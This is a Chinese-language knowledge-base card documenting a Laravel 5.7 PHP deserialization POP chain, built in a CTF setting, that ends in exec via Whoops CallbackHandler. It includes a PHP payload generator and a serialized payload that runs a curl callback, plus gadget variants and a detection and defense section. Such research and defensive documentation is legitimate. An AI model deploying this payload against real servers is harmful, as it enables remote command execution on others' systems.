---
id: web-php-deserialization-laravel-queuemanager-getconnector-call-user-func-pop
title: Laravel POP 链挖掘：ImportConfigurator::__destruct 经 QueueManager::connection→resolve→getConnector 的 call_user_func，借 ClosureWrapper/CallbackHandler 落地任意函数与单参命令执行
type: scenario
domain: web
path: web/php/deserialization
technique: laravel-queuemanager-getconnector-call-user-func-closurewrapper-callbackhandler
tags:
- php
- deserialization
- pop-chain
- laravel
- mockery
- whoops
- call-user-func
- source-mining
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:06:49+08:00'
  notes: 已对照原文核对：ImportConfigurator::__destruct→QueueManager::__call→connection→getDefaultDriver→getConfig→getConnector 的 call_user_func($this->connectors[$driver]) 与原文源码一致；收尾用 Mockery\ClosureWrapper::__invoke 执行 phpinfo（截图19，执行后伴随 connect() on boolean 报错）与 Whoops\Handler\CallbackHandler 的 exception 属性作 exec 首参执行 curl（截图21，本地 http.server 记录 GET /qing），均与原文 payload 一致。小瑕疵：卡片 PHP 生成脚本未给 exception 赋值（与原文 exp3 代码相同），实际可用 PoC 以其后给出的序列化串为准。Laravel 5.7 为 CTF 环境非版本区间，affected_versions 为空。dedup 与同入口 laravel832-importconfigurator-validgenerator-* 链中段/sink 不同，判 new。未在真实目标复测。
url: /docs/web/php/deserialization/web-php-deserialization-laravel-queuemanager-getconnector-call-user-func-pop/
draft: false
kb_aliases:
- QueueManager POP 链
- getConnector call_user_func
- connectors 任意函数调用
- Laravel 原生链挖掘
- CallbackHandler exec 链
- Mockery ClosureWrapper invoke
---

## 一句话结论

在 Laravel 5.7 的 vendor 中可从 `Symfony\Component\Routing\Loader\Configurator\ImportConfigurator::__destruct()` 出发：其 `$this->parent->addCollection($this->route)` 在 `parent` 为 `Illuminate\Queue\QueueManager` 时转入 `__call → connection() → getDefaultDriver() → getConfig() → getConnector()`，而 `getConnector()` 执行 `call_user_func($this->connectors[$driver])`，`connectors` 完全可控，等于任意 callable 调用；用 `Mockery\ClosureWrapper::__invoke` 可无参执行 `phpinfo` 等函数，换成 `Whoops\Handler\CallbackHandler::handle` 则把序列化时可控的 `exception` 属性作为第一个参数传给 `exec`/`system` 等函数，实现单参数命令执行（原文以本机 HTTP 回调验证）。

## 原理

- **入口 ImportConfigurator 析构**：`__destruct()` 执行 `$this->parent->addCollection($this->route)`；`parent` 可控。给它一个没有 `addCollection()` 方法的对象（如 `Illuminate\Queue\QueueManager`）即触发该对象的 `__call('addCollection', [$route])`。
- **QueueManager::__call 转发到 connection**：`__call($method,$parameters)` 返回 `$this->connection()->$method(...$parameters)`（同型代码也出现在 `Illuminate\Database\DatabaseManager`）。即先无参调用 `connection()`，再把 `$method` 转发到连接对象上。
- **connection 从可控配置取 driver**：`connection($name=null)` 中 `$name = $name ?: $this->getDefaultDriver()`；`getDefaultDriver()` 读 `$this->app['config']['queue.default']`。随后 `getConfig($name)` 返回 `$this->app['config']["queue.connections.{$name}"]`，其 `['driver']` 被传给 `getConnector($driver)`。`app` 是可控数组属性，因此 `queue.default` 与 `queue.connections.<name>.driver` 都能被指向任意键。
- **getConnector 的 call_user_func 是 sink**：`getConnector($driver)` 在 `connectors[$driver]` 存在时执行 `call_user_func($this->connectors[$driver])`。`connectors` 是可控属性，其值可以是函数名字符串、`[对象,'方法']`、`['类','静态方法']` 等任意 callable——这是本条链的核心原语：**无参调用任意 callable**。
- **为什么能带参数**：`__call` 把原方法的参数传给 `connection()` 返回的对象，而不是传给 connector；因此 connector 本身拿到的是零参数。要在最终函数上传入参数，需要一个“转发器”类：
  - `Mockery\ClosureWrapper`：`__invoke()` 执行 `call_user_func_array($this->closure, func_get_args())`，`func_get_args()` 为空，只能调零参函数（原文用 `phpinfo` 验证链通）。
  - `Whoops\Handler\CallbackHandler`：继承的 `Handler` 有 `exception/inspector/run` 三个私有属性，`handle()` 里 `$callable = $this->callable; $exception = $this->getException(); ... return $callable($exception, $inspector, $run);`。把 `callable` 设为 `exec`、`exception` 设为命令字符串，即 `exec('<命令>', null, null)`——执行一句话命令；`inspector/run` 为 null 不影响。
- **链的后半段为何报错也不影响**：`resolve()` 拿到 `getConnector()` 的返回值后会继续 `->connect($config)`；connector 返回 bool/null 时这里抛 “Call to a member function connect() on boolean” 致命错误，但 `call_user_func` 内的代码（phpinfo/exec）已在报错前执行完毕，原文截图即是先执行、后报错。
- **挖掘方法**：从常见析构/`__wakeup` 起点出发，对 `$this->X->method()` 形式找不存在方法触发 `__call`，再顺着 `__call` 的转发目标（connection/resolve/getConnector）找到 `call_user_func`，最后在 vendor 里找能把可控属性当函数/参数用的转发器类收尾。`ImportConfigurator` 是入口，`QueueManager` 是跳板，`ClosureWrapper`/`CallbackHandler` 是收尾。

## 触发条件

- 应用存在对不可信数据的 `unserialize()`，且 vendor 中装有 Laravel 5.7 框架（`ImportConfigurator`、`QueueManager`）以及 `mockery/mockery`、`filp/whoops`（常见 `require-dev` 依赖；生产误装或打包进镜像时成立）。
- `ImportConfigurator`/`QueueManager`/`ClosureWrapper`/`CallbackHandler` 的类与属性可被自动加载和反序列化赋值（protected/private 属性需在序列化串中正确表示类名前缀）。
- 攻击者能控制 `app['config']`（至少 `queue.default`、`queue.connections.<name>.driver`）与 `connectors` 数组；最终函数未被 `disable_functions` 禁用。
- 需要自定义 `Exception` 对象时可用 `CallbackHandler` 的 exception 属性传参；若只想调零参函数则 `ClosureWrapper` 即可。

## 利用步骤

1. 审计 vendor：搜索 `function __destruct` 找入口（`ImportConfigurator`），搜索 `function __call` 找跳板（`QueueManager`/`DatabaseManager`），再跟 `connection → getConfig → getConnector` 定位 `call_user_func($this->connectors[$driver])`。
2. 枚举可作收尾的类：`Mockery\ClosureWrapper::__invoke`（零参）、`Whoops\Handler\CallbackHandler::handle`（一个可控参数）。
3. 构造对象图：`ImportConfigurator->parent = QueueManager`；`QueueManager->app = ['config'=>['queue.default'=>'qing','queue.connections.qing'=>['driver'=>'qing']]]`；`QueueManager->connectors = ['qing'=>[<收尾对象>,'__invoke' 或 'handle']]`；`route=null`。
4. 收尾对象二选一：`ClosureWrapper(closure='phpinfo')` 验证链；`CallbackHandler(callable='exec', exception='curl http://<带外地址>/qing', inspector=null, run=null)` 执行命令。
5. 序列化后投递到 `unserialize()` 入口；观察带外 HTTP 回调/命令结果。
6. 若目标没有 `ImportConfigurator`，可换用其它“析构调用可控对象不存在方法”的入口；若没有 `QueueManager`，`DatabaseManager` 的同类 `__call→connection` 也可尝试。

## PoC

对象图生成（原文 exp3，`exec` 执行 curl 回调）：

```php
<?php
namespace Whoops\Handler {
    abstract class Handler { private $run = null; private $inspector = null; private $exception = null; }
    class CallbackHandler extends Handler {
        protected $callable;
        public function __construct($callable){ $this->callable = $callable; }
    }
}
namespace Illuminate\Queue {
    class QueueManager {
        protected $app; protected $connectors;
        public function __construct($a){
            $this->app = ['config'=>[
                'queue.default'=>'qing',
                'queue.connections.qing'=>['driver'=>'qing'],
            ]];
            $obj = new \Whoops\Handler\CallbackHandler($a);
            $this->connectors = ['qing'=>[$obj,'handle']];
        }
    }
}
namespace Symfony\Component\Routing\Loader\Configurator {
    class ImportConfigurator {
        private $parent; private $route;
        public function __construct($a){ $this->parent = new \Illuminate\Queue\QueueManager($a); $this->route = null; }
    }
}
namespace {
    echo serialize(new \Symfony\Component\Routing\Loader\Configurator\ImportConfigurator("exec"));
}
```

序列化串形态（`%00` 表示 `\0`；原文 payload 中 exception 被设为命令）：

```
O:64:"Symfony\Component\Routing\Loader\Configurator\ImportConfigurator":2:{s:72:"%00...%00parent";O:29:"Illuminate\Queue\QueueManager":2:{s:6:"%00*%00app";a:1:{s:6:"config";a:2:{s:13:"queue.default";s:4:"qing";s:22:"queue.connections.qing";a:1:{s:6:"driver";s:4:"qing";}}}s:13:"%00*%00connectors";a:1:{s:4:"qing";a:2:{i:0;O:27:"Whoops\Handler\CallbackHandler":4:{s:11:"%00*%00callable";s:4:"exec";s:27:"%00Whoops\Handler\Handler%00run";N;s:33:"%00Whoops\Handler\Handler%00inspector";N;s:33:"%00Whoops\Handler\Handler%00exception";s:31:"curl http://127.0.0.1:8833/qing";}i:1;s:6:"handle";}}}s:71:"%00...%00route";N;}
```

说明：原文用 `CallbackHandler` + `exec` 成功收到本机 HTTP 服务的 `GET /qing`；用 `ClosureWrapper` + `phpinfo` 时可见 phpinfo 输出后紧跟 `connect() on boolean` 报错。未在真实目标复跑。

## 变体与关联

- **收尾器变体**：`connectors[$driver]` 可直接是函数名（零参函数）或 `[对象,'方法']`；需要参数时找“把可控属性当参数传给 callable”的类，如 `CallbackHandler`、`ClosureWrapper`（零参）。
- **跳板变体**：`Illuminate\Database\DatabaseManager` 也有 `__call → connection() → resolve() → getConnector()` 的同型代码，缺少 `QueueManager` 时可替换；`resolve()` 内 `connect()->setConnectionName()` 的链式调用会导致后续报错，不影响前序执行。
- **入口变体**：任何“析构中对可控属性调用不存在方法”的类都可作为入口，例如 Faker 链用 `ImportConfigurator` / `PendingResourceRegistration` 触发 `__call`；本卡展示的是不依赖 Faker、走 Laravel 原生 QueueManager 的完整链。
- **关联卡**：`[[web-php-deserialization-laravel832-importconfigurator-validgenerator-call-user-func-system]]`（同入口不同中段，Faker 收尾）、`[[web-php-deserialization-laravel57-pendingresourceregistration-faker-validgen-system-char-escape]]`（同 CTF 的另一种链）、`[[web-php-deserialization-codeception-runprocess-pop-chains]]`（依赖生态中的其它析构入口）。

## 检测与防御

- **修复**：禁止对不可信数据 `unserialize()`；必须使用时用 `allowed_classes` 白名单并校验 HMAC，不把框架/测试依赖的类放进白名单。
- **依赖治理**：生产 `composer install --no-dev`，移除 `mockery/mockery`、`filp/whoops` 等 dev 依赖；升级 Laravel 与相关组件。
- **检测**：序列化串中出现 `ImportConfigurator`、`QueueManager`、`connectors`、`CallbackHandler`、`ClosureWrapper`、`queue.connections` 等类名/键名；`unserialize` 调用栈中的 `call_user_func` 与 `getConnector`；PHP 错误日志出现 `connect() on boolean` 且伴随命令执行痕迹。
- **加固**：`disable_functions` 收敛命令执行函数、Web 进程最小权限；对 `unserialize` 入口做类白名单与输入审计；监控异常带外请求与本地端口访问。
